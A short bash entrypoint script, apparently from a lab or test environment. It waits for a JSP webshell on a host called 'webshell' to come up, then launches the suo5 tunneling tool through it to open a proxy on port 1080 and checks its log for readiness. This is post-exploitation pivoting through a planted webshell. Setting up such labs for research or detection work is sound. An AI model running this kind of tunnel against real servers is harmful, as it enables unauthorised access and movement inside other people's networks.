#!/bin/bash
set -e

echo "[listenpost] waiting for webshell to compile JSP..."
sleep 10

echo "[listenpost] starting suo5 tunnel on 0.0.0.0:1080..."
/opt/suo5 -d -t http://webshell:8080/assets/java/suo5.jsp -mode auto --listen 0.0.0.0:1080 --no-heartbeat 2>&1 | tee /tmp/suo5.log &
SUO5_PID=$!

for i in $(seq 1 30); do
  if grep -q "tunnel is ready\|starting tunnel" /tmp/suo5.log 2>/dev/null; then
    touch /tmp/ready
    echo "[listenpost] tunnel is ready"
    break
  fi
  sleep 1
done

touch /tmp/ready
wait $SUO5_PID
